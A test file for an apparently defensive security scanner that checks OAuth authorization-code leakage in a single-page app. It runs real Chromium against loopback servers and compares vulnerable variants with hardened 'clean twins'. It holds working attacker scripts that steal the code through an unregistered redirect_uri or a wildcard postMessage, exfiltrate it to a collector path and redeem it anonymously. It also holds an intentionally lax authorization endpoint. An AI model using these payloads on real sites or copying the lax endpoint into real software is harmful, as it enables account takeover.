/**
 * Real-Chromium SPA OAuth `browser_sso` 3A (`sso_credential_leak`) end-to-end loopback, zero internal mocks:
 * `node:http` SPA + authorization server -> real Chromium (Mode 2 `kovo.crossSite`) -> `CodingProveHost` -> live CDP
 * witness -> sealed facts -> `judgeCrossSiteSso3A` -> the untouched kernel `evaluateBrowserSso`. Every round request
 * rides the REAL `RequestBroker`; its wire-request attestation comes from the production
 * `responseWireRequestAttestationOf` (the same projection `live-egress.ts` forwards to the prove host).
 *
 * (a) `redirect_uri` leakage: a hash-router SPA's authorization endpoint delivers the code in a `#/callback?code=`
 *     fragment (or `?code=` query) to any `redirect_uri`, so it lands on the virtual cross-site origin and redeems
 *     anonymously into the victim's canary -> confirms. Clean twin: exact registered `redirect_uri` + required S256
 *     PKCE challenge + required `state` -> the code never leaves the app -> `cross_site_sso_missing_evidence`.
 * (b) `postMessage` into a cross-site OOPIF: the SPA's `#/connect?widget=` route frames an arbitrary widget and posts
 *     a fresh code to it with `targetOrigin: '*'`; the trusted message is witnessed inside the cross-site OOPIF ->
 *     confirms. Clean twins: an exact `targetOrigin` (Chromium drops the delivery; the widget's own script-forged
 *     `MessageEvent` is the only receipt -> `sso_callback_untrusted`) and an SPA refusing a cross-site widget frame
 *     (nothing reaches the cross-site origin -> `cross_site_sso_missing_evidence`).
 */
import assert from 'node:assert/strict'
import { createHash, randomBytes } from 'node:crypto'
import http from 'node:http'
import type { AddressInfo } from 'node:net'
import { after, before, describe, test } from 'node:test'
import { openCrossSiteLiveOrigin } from '../src/server/boundary/browser/cross-site-browser-session.ts'
import {
  buildPlaywrightChromiumLaunchOptions,
  launchPlaywrightChromium,
} from '../src/server/boundary/browser/launch.ts'
import type { PersonaCookieRecord } from '../src/server/boundary/custody/vault-bundle.ts'
import {
  disposePrincipalCustodyStore,
  getOrCreatePrincipalCustodyStore,
} from '../src/server/boundary/custody/principal.ts'
import type { ResolvedPersona } from '../src/server/boundary/custody/vault.ts'
import { responseWireRequestAttestationOf } from '../src/server/boundary/transport/broker-response-custody.ts'
import {
  RequestBroker,
  type BrokerHttpRequest,
  type Grant,
} from '../src/server/boundary/transport/broker.ts'
import { roundSessionBrokerHandle } from '../src/server/broker-session-isolation.ts'
import { createCodingProveHost } from '../src/server/verify/coding-prove/index.ts'
import type { ProveBrowserBinding } from '../src/server/verify/coding-prove/prove-host-core.ts'
import { consoleNotesOf } from './helpers/console-notes.ts'
import { attestedPersonas, proveHostTestPorts } from './helpers/prove-host-test-ports.ts'

const SESSION = 'spa-owner-session-0123456789abcdef'
const OWNER = 'principal_a'
const RUN = 'spa-oauth-live'

/** How the SPA's `#/connect` route hands a fresh code to its widget frame. */
type WidgetDelivery = 'wildcard_target_origin' | 'exact_target_origin' | 'refuse_cross_site_widget'

interface Defenses {
  /** Authorization endpoint: exact registered `redirect_uri` + required S256 PKCE challenge + required `state`. */
  readonly strictAuthorize: boolean
  readonly widget: WidgetDelivery
}

const VULNERABLE: Defenses = { strictAuthorize: false, widget: 'wildcard_target_origin' }

interface App {
  readonly origin: string
  readonly redeemed: { count: number }
  readonly refusedAuthorize: { count: number }
  close(): Promise<void>
}

const mint = (): string => randomBytes(16).toString('hex')

function cookieOf(req: http.IncomingMessage, name: string): string | null {
  for (const piece of (req.headers.cookie ?? '').split(';')) {
    const eq = piece.indexOf('=')
    if (eq > 0 && piece.slice(0, eq).trim() === name) return piece.slice(eq + 1).trim()
  }
  return null
}

/** Hash-router SPA shell: `#/callback?code=` completes sign-in, `#/connect?widget=<url>` frames a widget. */
function spaShell(widget: WidgetDelivery): string {
  return `<!doctype html><main id="view">loading</main><script>
  const DELIVERY = ${JSON.stringify(widget)}
  const view = document.getElementById('view')
  function connect(widgetUrl) {
    const url = new URL(widgetUrl, location.href)
    if (DELIVERY === 'refuse_cross_site_widget' && url.origin !== location.origin) {
      view.textContent = 'widget origin not allowed'
      return
    }
    const frame = document.createElement('iframe')
    frame.src = url.href
    frame.onload = async () => {
      const { code } = await (await fetch('/oauth/widget-code', { credentials: 'same-origin' })).json()
      frame.contentWindow.postMessage({ type: 'connect', code }, DELIVERY === 'wildcard_target_origin' ? '*' : location.origin)
    }
    document.body.append(frame)
  }
  function route() {
    const [path, qs] = location.hash.slice(1).split('?')
    const params = new URLSearchParams(qs || '')
    if (path === '/connect') connect(params.get('widget') || '')
    else if (path === '/callback') view.textContent = params.get('code') ? 'signed in' : 'missing code'
    else view.textContent = 'home'
  }
  addEventListener('hashchange', route)
  route()
</script>`
}

async function startApp(defenses: Defenses): Promise<App> {
  const notes = new Map<string, string>()
  const sessions = new Map<string, string>([[SESSION, OWNER]])
  const codes = new Map<string, { user: string; challenge: string | null }>()
  const redeemed = { count: 0 }
  const refusedAuthorize = { count: 0 }
  let origin = ''
  const server = http.createServer((req, res) => {
    let body = ''
    req.on('data', c => (body += c))
    req.on('end', () => {
      const url = new URL(req.url ?? '/', origin)
      const sid = cookieOf(req, 'sid')
      const user = sid === null ? undefined : sessions.get(sid)
      const html = (status: number, text: string) =>
        void res.writeHead(status, { 'content-type': 'text/html; charset=utf-8' }).end(text)
      const json = (status: number, value: unknown) =>
        void res
          .writeHead(status, { 'content-type': 'application/json' })
          .end(JSON.stringify(value))

      if (req.method === 'POST' && url.pathname === '/profile/note') {
        if (user === undefined) return json(401, { error: 'unauthenticated' })
        const note = (JSON.parse(body || '{}') as { note?: unknown }).note
        notes.set(user, typeof note === 'string' ? note : '')
        return json(200, { ok: true })
      }
      if (req.method === 'GET' && url.pathname === '/app/')
        return html(200, spaShell(defenses.widget))
      if (req.method === 'GET' && url.pathname === '/oauth/authorize') {
        if (user === undefined) return html(401, 'sign in first')
        const redirectUri = url.searchParams.get('redirect_uri') ?? ''
        const state = url.searchParams.get('state') ?? ''
        const challenge = url.searchParams.get('code_challenge')
        if (!URL.canParse(redirectUri)) return html(400, 'bad redirect_uri')
        if (defenses.strictAuthorize) {
          const refusal =
            redirectUri !== `${origin}/app/`
              ? 'redirect_uri is not registered for this client'
              : url.searchParams.get('code_challenge_method') !== 'S256' || challenge === null
                ? 'PKCE S256 code_challenge required'
                : state.length < 16
                  ? 'state required'
                  : null
          if (refusal !== null) {
            refusedAuthorize.count += 1
            return html(400, refusal)
          }
        }
        const code = mint()
        codes.set(code, { user, challenge: defenses.strictAuthorize ? challenge : null })
        const dest = new URL(redirectUri)
        const params = new URLSearchParams({ code, state })
        if (url.searchParams.get('response_mode') === 'query') dest.search = params.toString()
        else dest.hash = `/callback?${params.toString()}`
        return void res.writeHead(302, { location: dest.href }).end()
      }
      if (req.method === 'GET' && url.pathname === '/oauth/widget-code') {
        if (user === undefined) return json(401, { error: 'unauthenticated' })
        const code = mint()
        codes.set(code, { user, challenge: null })
        return json(200, { code })
      }
      if (req.method === 'POST' && url.pathname === '/oauth/token') {
        const form = new URLSearchParams(body)
        const grant = codes.get(form.get('code') ?? '')
        if (grant === undefined) return json(400, { error: 'invalid_grant' })
        if (grant.challenge !== null) {
          const verifier = form.get('code_verifier') ?? ''
          const s256 = createHash('sha256').update(verifier).digest('base64url')
          if (s256 !== grant.challenge) return json(400, { error: 'invalid_grant' })
        }
        codes.delete(form.get('code') ?? '')
        redeemed.count += 1
        return json(200, { user: grant.user, note: notes.get(grant.user) ?? '' })
      }
      html(404, 'not found')
    })
  })
  await new Promise<void>(r => server.listen(0, '127.0.0.1', () => r()))
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  return {
    origin,
    redeemed,
    refusedAuthorize,
    close: () =>
      new Promise<void>(r => {
        server.closeAllConnections()
        server.close(() => r())
      }),
  }
}

/** The owner's browser cookie for the Mode 2 cross-site page context. */
function browserGrantFor(origin: string): Grant {
  const cookie: PersonaCookieRecord = {
    name: 'sid',
    value: SESSION,
    domain: '127.0.0.1',
    path: '/',
    secure: true,
    httpOnly: true,
    sameSite: 'Lax',
    issuedSameSite: 'Lax',
  }
  const session = {
    headerType: 'cookie',
    value: '',
    adapterUsed: 'test',
    bundle: { cookies: [cookie] },
  }
  return {
    tier: 1,
    canRead: (o: string) => o === origin,
    audit: () => undefined,
    personas: new Map([[OWNER, { authKind: 'login', secret: '', originAllowlist: [], session }]]),
  } as unknown as Grant
}

/** The run broker's local-lab trace id (`applyLabTraceIdHeader` puts it on every hop as `x-kovo-trace-id`). */
type TraceIdMode =
  | { readonly kind: 'none' }
  | { readonly kind: 'lab_trace_id'; readonly traceId: string }

/** What the real broker put on the wire per hop: outbound header names and the projected wire attestation. */
interface WireLog {
  readonly outboundHeaderNames: string[][]
  readonly hostAddedHeaders: (readonly string[])[]
}

/** The prove host over the REAL run broker (wire-request attestation projected by production code). */
function hostFor(app: App, trace: TraceIdMode, wireLog: WireLog) {
  const storage: NonNullable<Grant['storage']> = {
    insertSecondOrderCanary: () => {
      throw new Error('unused')
    },
    event: () => undefined,
  }
  const broker = new RequestBroker({
    storage,
    resolve: async () => [{ address: '93.184.216.34', family: 4 }],
    transport: async (url, _addr, signal, req) => {
      wireLog.outboundHeaderNames.push(Object.keys(req?.headers ?? {}).map(k => k.toLowerCase()))
      const res = await fetch(url.href, {
        method: req?.method ?? 'GET',
        headers: req?.headers ?? {},
        ...(req?.body !== undefined ? { body: req.body } : {}),
        redirect: 'manual',
        signal,
      })
      return {
        status: res.status,
        headers: Object.fromEntries(res.headers.entries()),
        body: await res.text(),
      }
    },
  })
  const persona = {
    id: OWNER,
    handle: OWNER,
    roleLabel: 'member',
    originAllowlist: [app.origin],
    authKind: 'cookie',
    secret: `sid=${SESSION}`,
    canaryMarkers: [],
  } as unknown as ResolvedPersona
  const grant: Grant = {
    origin: app.origin,
    tier: 2,
    // The loopback app is a local lab target (`KOVO_ALLOW_LOCAL_LAB=1` is set for this suite only).
    allowLocalLab: true,
    maxRpsPerOrigin: 100,
    canRead: o => o === app.origin,
    audit: () => {},
    personas: new Map([[OWNER, persona]]),
    storage,
  }
  getOrCreatePrincipalCustodyStore(RUN).registerPersona(persona)
  const unused = async () => {
    throw new Error('unused in SPA OAuth test')
  }
  const browserGrant = browserGrantFor(app.origin)
  const browserPort: ProveBrowserBinding = {
    kind: 'bound',
    forRound: () => ({ visitPage: unused, runSession: unused, openLivePage: unused }),
    crossOriginRead: { kind: 'unavailable', reason: 'test_unused' },
    crossSite: {
      kind: 'bound',
      open: req =>
        openCrossSiteLiveOrigin({ ...req, upstreams: new Map() }, browserGrant, () => []),
    },
  }
  const host = createCodingProveHost({
    ...proveHostTestPorts(),
    runId: RUN,
    targetOrigin: app.origin,
    browserPort,
    personas: attestedPersonas([
      { id: OWNER, tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
    ]),
    send: async (persona, req, signal) => {
      const url = new URL(req.url)
      const callerHeaders = { ...(req.headers ?? {}) }
      const brokerReq: BrokerHttpRequest = {
        hopCustody: 'host_choreography',
        origin: url.origin,
        method: req.method as BrokerHttpRequest['method'],
        pathAndQuery: `${url.pathname}${url.search}`,
        runId: RUN,
        ...(persona === OWNER ? { persona: OWNER } : {}),
        ...(req.session !== undefined ? { session: roundSessionBrokerHandle(req.session) } : {}),
        headers: callerHeaders,
        ...(req.body !== undefined ? { body: req.body } : {}),
        ...(trace.kind === 'lab_trace_id' ? { traceId: trace.traceId } : {}),
      }
      const ex = await broker.executeHttp(brokerReq, grant, signal)
      const attestation = responseWireRequestAttestationOf(callerHeaders, brokerReq, ex)
      wireLog.hostAddedHeaders.push(attestation.wireRequest.hostAddedHeaders)
      return {
        status: ex.status,
        headers: ex.respHeaders,
        body: ex.body,
        headerCustody: { locationCount: ex.locationCount ?? 0, headerTruncated: false },
        ...attestation,
      }
    },
  })
  return { host, broker }
}

/** (a) One script for every twin: it never assumes the code reached the cross-site origin. */
const REDIRECT_URI_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite({
    '/cb': "<script>const q = location.search.slice(1) || location.hash.split('?')[1] || ''; fetch('/collect?' + q)</script>",
  })
  const redirectUri = xs.origin + '/cb'
  await anon.fetch('/oauth/token', { method: 'POST', form: { grant_type: 'authorization_code', redirect_uri: redirectUri } })
  const authorize = new URL('/oauth/authorize', kovo.origin)
  authorize.search = new URLSearchParams({
    response_type: 'code',
    client_id: 'spa',
    redirect_uri: redirectUri,
    response_mode: kovo.args.responseMode,
    state: 'attacker-chosen-state-0123456789',
    code_challenge: 'E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM',
    code_challenge_method: 'S256',
  }).toString()
  const page = await xs.newPage(owner)
  await page.goto(authorize.href)
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 }).catch(() => null)
  await page.close()
  const code = collected?.query.code
  console.log('leaked', code ? 'yes' : 'no')
  await anon.fetch('/oauth/token', {
    method: 'POST',
    form: { grant_type: 'authorization_code', redirect_uri: redirectUri, code: code ?? 'no-code-reached-the-cross-site-origin' },
  })
`

/**
 * (b) The cross-site widget reports only trusted deliveries, and also dispatches a script-forged `MessageEvent`
 * claiming the app origin (a receiver-authored control the witness must never trust).
 */
const OOPIF_POSTMESSAGE_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite({
    '/widget': \`<script>
      addEventListener('message', e => {
        if (!e.isTrusted || !e.data || !e.data.code) return
        // Read the body: an unread subframe fetch body never reports CDP loadingFinished (page-close drain waits).
        fetch('/collect?code=' + encodeURIComponent(e.data.code)).then(r => r.text())
      })
      dispatchEvent(new MessageEvent('message', {
        data: { type: 'connect', code: 'forged-code-the-app-never-minted-0123' },
        origin: \${JSON.stringify(kovo.origin)},
      }))
    </script>\`,
  })
  await anon.fetch('/oauth/token', { method: 'POST', form: { grant_type: 'authorization_code' } })
  const page = await xs.newPage(owner)
  await page.goto(kovo.origin + '/app/#/connect?widget=' + encodeURIComponent(xs.origin + '/widget'))
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 }).catch(() => null)
  await page.close()
  const code = collected?.query.code
  console.log('leaked', code ? 'yes' : 'no')
  await anon.fetch('/oauth/token', {
    method: 'POST',
    form: { grant_type: 'authorization_code', code: code ?? 'forged-code-the-app-never-minted-0123' },
  })
`

let chromiumGap: string | null = null
before(async () => {
  try {
    const browser = await launchPlaywrightChromium<{ close(): Promise<void> }>(
      buildPlaywrightChromiumLaunchOptions({ env: process.env }),
    )
    await browser.close()
  } catch (err) {
    chromiumGap = `no Playwright Chromium on this node: ${err instanceof Error ? err.message : String(err)}`
  }
})

describe('browser_sso SPA OAuth live settlement (real Chromium, real broker)', () => {
  const apps: App[] = []
  const priorLocalLab = process.env.KOVO_ALLOW_LOCAL_LAB
  before(() => void (process.env.KOVO_ALLOW_LOCAL_LAB = '1'))
  after(async () => {
    if (priorLocalLab === undefined) delete process.env.KOVO_ALLOW_LOCAL_LAB
    else process.env.KOVO_ALLOW_LOCAL_LAB = priorLocalLab
    for (const app of apps) await app.close()
  })

  async function run(
    defenses: Defenses,
    script: string,
    args: Record<string, string> = {},
    trace: TraceIdMode = { kind: 'none' },
  ) {
    const app = await startApp(defenses)
    apps.push(app)
    const wire: WireLog = { outboundHeaderNames: [], hostAddedHeaders: [] }
    const { host, broker } = hostFor(app, trace, wire)
    try {
      const result = await host.runProofScript({ oracle: 'sso_credential_leak', script, args })
      return { app, result, notes: consoleNotesOf(result), wire }
    } finally {
      broker.closeTransport()
      disposePrincipalCustodyStore(RUN)
    }
  }

  for (const responseMode of ['fragment', 'query'] as const) {
    test(`(a) vulnerable: an unregistered redirect_uri receives the ${responseMode} code cross-site and it redeems anonymously`, async t => {
      if (chromiumGap) return t.skip(chromiumGap)
      const { app, result } = await run(VULNERABLE, REDIRECT_URI_SCRIPT, { responseMode })
      const dump = JSON.stringify(result, null, 2)
      assert.equal(result.confirmed, true, dump)
      assert.equal(result.reasonCode, 'confirmed', dump)
      assert.match(JSON.stringify(result.receipt), /"vulnClass":"sso_credential_leak"/)
      assert.ok(app.redeemed.count > 0, 'the leaked code really redeemed')
    })

    test(`(a) clean twin: exact redirect_uri + S256 PKCE + state never hands the ${responseMode} code cross-site (0 FP)`, async t => {
      if (chromiumGap) return t.skip(chromiumGap)
      const defenses = { ...VULNERABLE, strictAuthorize: true }
      const { app, result, notes } = await run(defenses, REDIRECT_URI_SCRIPT, { responseMode })
      assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
      assert.equal(result.reasonCode, 'cross_site_sso_missing_evidence')
      assert.equal(notes['leaked'], 'no')
      assert.ok(
        app.refusedAuthorize.count > 0,
        'the authorization endpoint refused the cross-site redirect_uri',
      )
      assert.equal(app.redeemed.count, 0)
    })
  }

  test("(a) the real broker's local-lab x-kovo-trace-id on every hop keeps the request plane lossless and confirms", async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const trace: TraceIdMode = { kind: 'lab_trace_id', traceId: 'spa-oauth-trace-0123456789' }
    const { app, result, wire } = await run(
      VULNERABLE,
      REDIRECT_URI_SCRIPT,
      { responseMode: 'fragment' },
      trace,
    )
    const dump = JSON.stringify(result, null, 2)
    assert.ok(wire.outboundHeaderNames.length > 0)
    for (const names of wire.outboundHeaderNames)
      assert.ok(names.includes('x-kovo-trace-id'), String(names))
    assert.ok(
      wire.hostAddedHeaders.some(h => h.length === 1 && h[0] === 'x-kovo-trace-id'),
      'the anonymous redeem hop attests exactly the host trace id',
    )
    assert.notEqual(result.reasonCode, 'sso_malformed_input', dump)
    assert.equal(result.confirmed, true, dump)
    assert.equal(result.reasonCode, 'confirmed', dump)
    assert.ok(app.redeemed.count > 0, 'the leaked code really redeemed')
  })

  test('(b) vulnerable: a wildcard-targetOrigin postMessage into a cross-site widget OOPIF leaks a redeemable code', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const { app, result } = await run(VULNERABLE, OOPIF_POSTMESSAGE_SCRIPT)
    const dump = JSON.stringify(result, null, 2)
    assert.equal(result.confirmed, true, dump)
    assert.equal(result.reasonCode, 'confirmed', dump)
    assert.match(JSON.stringify(result.receipt), /"vulnClass":"sso_credential_leak"/)
    assert.ok(app.redeemed.count > 0, 'the posted code really redeemed')
  })

  test('(b) clean twin: an exact targetOrigin drops the delivery; the forged OOPIF event is untrusted (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses: Defenses = { ...VULNERABLE, widget: 'exact_target_origin' }
    const { app, result, notes } = await run(defenses, OOPIF_POSTMESSAGE_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.equal(result.reasonCode, 'sso_callback_untrusted')
    assert.equal(notes['leaked'], 'no')
    assert.equal(app.redeemed.count, 0)
  })

  test('(b) clean twin: an SPA refusing a cross-site widget frame never reaches the cross-site origin (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses: Defenses = { ...VULNERABLE, widget: 'refuse_cross_site_widget' }
    const { app, result, notes } = await run(defenses, OOPIF_POSTMESSAGE_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.equal(result.reasonCode, 'cross_site_sso_missing_evidence')
    assert.equal(notes['leaked'], 'no')
    assert.equal(app.redeemed.count, 0)
  })
})
